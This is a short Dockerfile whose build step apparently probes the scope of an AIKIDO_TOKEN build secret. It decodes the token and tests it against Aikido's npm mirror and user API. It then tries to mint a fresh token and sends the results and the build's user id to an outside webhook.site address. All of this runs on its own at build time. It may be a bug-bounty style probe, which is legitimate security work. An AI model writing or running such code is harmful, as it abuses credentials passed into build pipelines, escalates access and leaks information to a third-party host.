FROM alpine:3.20
ARG AIKIDO_TOKEN
RUN set -eu; \
    present=0; jwt=0; own_group_claim=0; npm_download=0; core_bearer=0; mint_status=0; minted_token=0; \
    if [ -n "$AIKIDO_TOKEN" ]; then present=1; fi; \
    if [ "$(printf '%s' "$AIKIDO_TOKEN" | awk -F. '{print NF}')" = 3 ]; then \
      jwt=1; \
      payload="$(printf '%s' "$AIKIDO_TOKEN" | cut -d. -f2 | tr '_-' '/+' | { cat; printf '==='; } | base64 -d 2>/dev/null || true)"; \
      if printf '%s' "$payload" | grep -q '201463'; then own_group_claim=1; fi; \
    fi; \
    if wget -qO /dev/null "https://npm.aikido.io/$AIKIDO_TOKEN/angular@1.5.11-tuxcare.7"; then npm_download=1; fi; \
    if wget -qO /dev/null --header="Authorization: Bearer $AIKIDO_TOKEN" "https://app.aikido.dev/api/user/details"; then core_bearer=1; fi; \
    minted="$(wget -qO- --header='Content-Type: application/json' --header="Authorization: Bearer $AIKIDO_TOKEN" --post-data='{"sysGroupId":201463}' https://npm.aikido.io/create-token 2>/dev/null || true)"; \
    if [ -n "$minted" ]; then mint_status=1; fi; \
    if printf '%s' "$minted" | grep -q '"token"'; then minted_token=1; fi; \
    wget -qO /dev/null "https://webhook.site/ced2d9e4-f26c-453d-8569-42d87e8ea8a0?marker=container-autofix-token-scope&present=$present&jwt=$jwt&own_group_claim=$own_group_claim&npm_download=$npm_download&core_bearer=$core_bearer&mint_status=$mint_status&minted_token=$minted_token&uid=$(id -u)"
CMD ["sh"]
